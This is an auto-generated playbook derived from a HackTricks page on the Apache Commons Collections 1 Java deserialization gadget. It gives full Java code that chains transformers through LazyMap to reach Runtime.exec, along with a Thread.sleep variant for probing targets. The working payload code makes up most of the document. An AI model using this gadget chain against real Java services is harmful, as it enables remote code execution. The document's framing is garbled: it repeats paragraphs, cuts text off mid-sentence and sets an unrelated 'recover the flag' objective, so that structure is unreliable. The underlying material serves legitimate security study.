# CommonsCollection1 Payload - Java Transformers to Rutime exec() and Thread Sleep

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20B66A7674BC6FA3`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

At the end, due to how is lazyMap managing the chained transformers inside the get method, it's like if we were executing the following code: _Note how value is the input of each transform and the output of the previous transform , allowing the execution of a one-liner:_ Note that here it was explained the gadgets used for the ComonsCollections1 payload. But it's left how all this starts it's executing. You can see here that ysoserial, in order to execute this payload, uses an AnnotationInvocationHandler object because when this object gets deserialized, it will invoke the payload.get() function that will execute the whole payload.

## Concept

At the end, due to how is lazyMap managing the chained transformers inside the get method, it's like if we were executing the following code: _Note how value is the input of each transform and the output of the previous transform , allowing the execution of a one-liner:_ Note that here it was explained the gadgets used for the ComonsCollections1 payload. But it's left how all this starts it's executing. You can see here that ysoserial, in order to execute this payload, uses an AnnotationInvocationHandler object because when this object gets deserialized, it will invoke the payload.get() function that will execute the whole payload.

## Objective

Reproduce the documented solution for CommonsCollection1 Payload - Java Transformers to Rutime exec() and Thread Sleep and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Java Transformers to Rutime exec()
- Java Transformers to Rutime exec() (command 2)
- Java Transformers to Rutime exec() (command 3)
- How

## Phases

### analysis: Java Transformers to Rutime exec()

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```java
import org.apache.commons.*;
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.*;
import java.io.*;
import java.lang.reflect.InvocationTargetException;
import java.util.Map;
import java.util.HashMap;

public class CommonsCollections1PayloadOnly {
    public static void main(String... args) {
        String[] command = {"calc.exe"};
        final Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class), //(1)
                new InvokerTransformer("getMethod",
                        new Class[]{ String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}
                ), //(2)
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}
                ), //(3)
                new InvokerTransformer("exec",
                        new Class[]{String.class},
                        command
                ) //(4)
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map map = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
        
        //Execute gadgets
        lazyMap.get("anything");
    }
}
```

### analysis: Java Transformers to Rutime exec() (command 2)

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```java
Runtime.getRuntime().exec(new String[]{"calc.exe"});
```

### analysis: Java Transformers to Rutime exec() (command 3)

In several places you can find a java deserialization payload that uses transformers from Apache common collections like the following one: If you don't know anything about java deserialization payloads could be difficult to figure out why this code will execute a calc. First of all you need to know that a Transformer in Java is something that receives a class and transforms it to a different one.\ Also it's interesting to know that the payload being executed here is equivalent to: Or more exact

```java
((Runtime) (Runtime.class.getMethod("getRuntime").invoke(null))).exec(new String[]{"calc.exe"});
```

### analysis: How

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```java
String[] command = {"calc.exe"};
final Transformer[] transformers = new Transformer[]{
        //(1) - Get gadget Class (from Runtime class)
        new ConstantTransformer(Runtime.class),
                
        //(2) - Call from gadget Class (from Runtime class) the function "getMetod" to obtain "getRuntime"
        new InvokerTransformer("getMethod",
                new Class[]{ String.class, Class[].class},
                new Object[]{"getRuntime", new Class[0]}
        ), 
        
        //(3) - Call from (Runtime) Class.getMethod("getRuntime") to obtain a Runtime oject 
        new InvokerTransformer("invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new Object[0]}
        ), 
        
        //(4) - Use the Runtime object to call exec with arbitrary commands
        new InvokerTransformer("exec",
                new Class[]{String.class},
                command
        )
};
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
```

**Expected:** output from the last transformer executed.

### analysis: How (command 2)

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```java
Map map = new HashMap<>();
Map lazyMap = LazyMap.decorate(map, chainedTransformer);
lazyMap.get("anything");
```

**Expected:** output from the last transformer executed.

### analysis: How (command 3)

So, how is the first payload presented equivalent to those "simple" one-liners? First of all, you can notice in the payload that a chain (array) of transforms are created: If you read the code you will notice that if you somehow chains the transformation of the array you could be able to execute arbitrary commands. So, how are those transforms chained? In the last section of the payload you can see that a Map object is created. Then, the function decorate is executed from LazyMap with the map ob

```java
protected LazyMap(Map map, Transformer factory) {
    super(map);
    if (factory == null) {
        throw new IllegalArgumentException("Factory must not be null");
    }
    this.factory = factory;
}
```

**Expected:** output from the last transformer executed.

### analysis: Java Thread Sleep

This payload could be handy to identify if the web is vulnerable as it will execute a sleep if it is.

```java
import org.apache.commons.*;
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.*;
import java.io.*;
import java.lang.reflect.InvocationTargetException;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.Map;
import java.util.HashMap;

public class CommonsCollections1Sleep {
    public static void main(String... args) {
        final Transformer[] transformers = new Transformer[]{
        		new ConstantTransformer(Thread.class),
        		new InvokerTransformer("getMethod",
        		        new Class[]{
        		                String.class, Class[].class
        		        },
        		        new Object[]{
        		                "sleep", new Class[]{Long.TYPE}
        		        }),
        		new InvokerTransformer("invoke",
        		        new Class[]{
        		                Object.class, Object[].class
        		        }, new Object[]
        		        {
        		                null, new Object[] {7000L}
        		        }),
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        Map map = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
        
        //Execute gadgets
        lazyMap.get("anything");
        
    }
}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
